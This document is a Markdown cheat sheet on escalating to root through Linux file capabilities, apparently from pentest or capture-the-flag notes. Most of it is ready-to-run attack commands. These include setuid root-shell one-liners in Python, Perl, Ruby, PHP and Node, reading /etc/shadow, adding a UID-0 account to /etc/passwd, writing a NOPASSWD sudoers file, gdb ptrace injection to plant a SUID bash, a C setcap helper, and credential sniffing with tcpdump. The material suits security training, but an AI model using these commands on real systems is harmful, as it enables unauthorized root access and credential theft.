# Capabilities

Linux capabilities split root's privileges into small units (for example `cap_setuid`, `cap_dac_read_search`, `cap_sys_admin`). File capabilities are stored in the `security.capability` extended attribute. A binary with `cap_setuid+ep` can change its UID to 0 even when the file is not SUID root.

Check every executable for capabilities:

```bash
getcap -r / 2>/dev/null
```

Also inspect your own process and shell capabilities:

```bash
capsh --print 2>/dev/null
grep -E 'Cap(Inh|Prm|Eff|Bnd|Amb)' /proc/self/status
getpcaps $$ 2>/dev/null
```

Decode hex capability sets:

```bash
capsh --decode=0000003fffffffff 2>/dev/null
```

File capability flags:

```text
e  effective: capability is active when the binary runs
p  permitted: capability can be enabled by the process
i  inheritable: passed through exec to children (rarely useful alone)
```

`getcap` output like `cap_setuid=ep` or `cap_setuid+ep` means the binary can act with `cap_setuid` immediately. `+p` without `e` may still be usable if the program raises capabilities itself; focus on `e` first.

## High-Value Capabilities

| Capability | What it gives you |
| --- | --- |
| `cap_setuid` | Set UID to 0; full root if a program can call `setuid(0)` |
| `cap_setgid` | Set GID to 0 or another target group; useful for group-readable files |
| `cap_dac_read_search` | Bypass file read/traverse permission checks (read `/etc/shadow`, `/root/flag`) |
| `cap_dac_override` | Bypass file read/write/execute permission checks (modify `/etc/passwd`) |
| `cap_sys_ptrace` | Attach to root processes and inject/read memory |
| `cap_sys_admin` | Broad kernel/admin powers, including mounts and many container escapes |
| `cap_sys_module` | Load kernel modules = kernel code execution |
| `cap_fowner` | Bypass ownership checks on chmod/chown; can set SUID on root-owned binaries |
| `cap_setfcap` | Set file capabilities on files, e.g. grant `cap_setuid` to a helper |
| `cap_chown` | Change file ownership; sometimes useful with writable system files |
| `cap_net_raw` | Raw sockets/packet capture (sniff credentials, not direct root) |
| `cap_net_admin` | Network configuration (iptables/routes); useful for pivoting |

## cap_setuid

Any executable that can run code while holding `cap_setuid+ep` can become root. Interpreter binaries are the easiest.

Python:

```bash
python3 -c 'import os; os.setuid(0); os.setgid(0); os.system("/bin/sh")'
```

Perl:

```bash
perl -e 'use POSIX qw(setuid setgid); setuid(0); setgid(0); exec "/bin/sh";'
```

Ruby:

```bash
ruby -e 'Process::Sys.setuid(0); Process::Sys.setgid(0); exec "/bin/sh"'
```

PHP:

```bash
php -r 'posix_setuid(0); posix_setgid(0); system("/bin/sh");'
```

Node.js:

```bash
node -e 'process.setuid(0); process.setgid(0); require("child_process").execSync("/bin/sh", {stdio: "inherit"})'
```

If a custom binary has `cap_setuid`, check whether it calls `setuid()` with a user-controlled numeric argument, or whether it executes a command after dropping to a user you can influence. Running `getpcaps <pid>`/`capsh --print` after execution helps confirm effective capabilities.

## cap_setgid

`cap_setgid` alone does not give UID 0, but if the target lets you set GID 0 or another privileged group you may read group-protected files:

```bash
python3 -c 'import os; os.setgid(0); os.system("/bin/sh")'
id
```

Use it to read files owned by that group, or combine with files/scripts writable by that group. Check target permissions before assuming it is enough for root.

## cap_dac_read_search

This capability bypasses file read and directory traverse permission checks. If an interpreter or file-reading tool has it, read files you normally cannot:

```bash
python3 -c 'print(open("/etc/shadow").read())'
python3 -c 'print(open("/root/flag.txt").read())'
```

If `tar` has `cap_dac_read_search`, archive and print the target:

```bash
tar -cf - /etc/shadow 2>/dev/null | tar -xOf -
```

Other useful binaries with this capability: `cat`, `less`, `cp`, `base64`, `find`, custom file readers. Read `/etc/shadow`, SSH keys, cloud credentials, or the flag directly.

## cap_dac_override

This bypasses read/write/execute permission checks (but not immutable files or read-only mounts). The classic path is writing a root account into `/etc/passwd`:

```bash
openssl passwd -6 pwned
# Copy the $6$... hash into the command below, replacing HASH.
python3 -c 'open("/etc/passwd", "a").write("pwned:HASH:0:0:root:/root:/bin/bash\n")'
su pwned
```

With `HASH` substituted, `su pwned` uses password `pwned` and gives UID 0. Back up `/etc/passwd` first in a real environment.

Other options with `cap_dac_override`:

```bash
# Read shadow/hash files
python3 -c 'print(open("/etc/shadow").read())'

# Overwrite /etc/sudoers or add a sudoers.d file
python3 -c 'open("/etc/sudoers.d/pwn", "w").write("user ALL=(ALL) NOPASSWD: ALL\n")'
```

If the binary with `cap_dac_override` does not let you run arbitrary code, test whether it writes to a path you control (for example archive tools, editors, `cp`, `tee`).

## cap_sys_ptrace

`cap_sys_ptrace` can bypass ptrace access checks and attach to root-owned processes. With `gdb` available, attach to a root process and either read its memory for secrets or call `system()`/inject code:

```bash
gdb -p 1
# inside gdb, depending on symbols/architecture:
call (int)system("cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash")
```

Process choice matters; a root service with a loaded libc or predictable symbols is easier. For custom automation, write a small C ptrace injector or use `gdb` batch mode. You can also inspect `/proc/<pid>/mem` and `/proc/<pid>/environ` when ptrace permissions allow; look for tokens or root process credentials.

## cap_sys_admin

`cap_sys_admin` is extremely broad. On a host it can mount filesystems, create device nodes, manipulate namespaces, and often reach root through kernel interfaces. In a container it is the classic escape capability (cgroup release_agent, overlayfs, host bind mounts, `nsenter` with host namespaces).

Useful checks:

```bash
capsh --print
cat /proc/self/mountinfo | head
```

On a privileged container or host process:

```bash
# If host filesystem is visible under /mnt or /host
mount --bind / /mnt 2>/dev/null
```

For container-specific escape paths (cgroup v1 `release_agent`, `/proc/sysrq-trigger`, core_pattern, block device mounts, hung task), see `container-escape.md`. Treat `cap_sys_admin` as root-equivalent until proven otherwise.

## cap_sys_module

Loading a kernel module gives kernel-level code execution and therefore root. If a binary with `cap_sys_module+ep` can load a module (for example `insmod`, `modprobe`, or a custom loader), compile a module matching the running kernel:

```bash
uname -r
```

A minimal module init function can call `commit_creds(prepare_kernel_cred(NULL))` (kernel API varies by version) or simply run a usermodehelper. Kernel headers/`gcc` may be missing; if `/lib/modules/$(uname -r)/build` is absent, this path is harder. `modprobe` may also be restricted by module signing (`Secure Boot` / `CONFIG_MODULE_SIG_FORCE`).

## cap_fowner

`cap_fowner` bypasses permission checks that normally require owning a file, including `chmod`. If an executable with `cap_fowner+ep` lets you chmod arbitrary paths, set SUID on a shell or helper binary:

```bash
chmod u+s /bin/bash
/bin/bash -p
id
```

Some container filesystems are mounted `nosuid`, in which case the SUID bit is ignored. Check `mount` for `nosuid`. If `chmod` itself is the capability-bearing binary or an interpreter holds the capability, invoke the chmod syscall directly.

## cap_setfcap

`cap_setfcap` lets a process set file capabilities (the `security.capability` xattr). If you can use a capability-bearing binary to set file caps, grant `cap_setuid` to a helper you control:

```c
#include <unistd.h>

int main(void) {
    setuid(0);
    setgid(0);
    execl("/bin/sh", "sh", NULL);
    return 0;
}
```

```bash
gcc -o /tmp/rootbin /tmp/rootbin.c
setcap cap_setuid+ep /tmp/rootbin
/tmp/rootbin
```

If `setcap` itself has the capability, use it directly. If an interpreter has `cap_setfcap`, call `setcap` through it or use `setxattr` on an executable file. Filesystem support for `security.capability` is required (ext4/xfs/overlayfs usually support it; `nosuid` mount or `nouser_xattr` may not).

## cap_chown And Other Capabilities

`cap_chown` allows changing file ownership regardless of current owner. Useful when combined with group/permission writes, or to chown a file to root before another service uses it. By itself it is often not enough because `chown` clears SUID bits and you may not be able to set them afterward.

`cap_net_raw`:

```bash
# If tcpdump has cap_net_raw+ep
tcpdump -i any -w /tmp/cap.pcap
```

Packet capture may reveal credentials in HTTP/FTP/Telnet traffic or internal service traffic. `cap_net_admin` enables interface/route/iptables manipulation and is useful for pivoting; `cap_net_bind_service` only allows binding low ports and is rarely a privesc.

## Capability Checklist

1. Run `getcap -r / 2>/dev/null` and inspect every result.
2. Check `capsh --print` and `/proc/self/status` for capabilities on your current process.
3. Look up the capability-bearing binary on GTFOBins under its capability section.
4. Prioritize `cap_setuid`, `cap_dac_read_search`, `cap_dac_override`, `cap_fowner`, `cap_setfcap`, `cap_sys_admin`, and `cap_sys_ptrace`.
5. Remember capabilities on interpreter scripts may be ignored; use ELF binaries.
6. In containers, remember the capability bounding set may block actions even when a file capability exists.

## References

- [HackTricks: Linux Capabilities](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#capabilities)
- [GTFOBins: Capabilities](https://gtfobins.github.io/)
- [Linux man: capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [Libcap / setcap](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [PayloadsAllTheThings: Linux Privilege Escalation](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Linux%20Privilege%20Escalation)
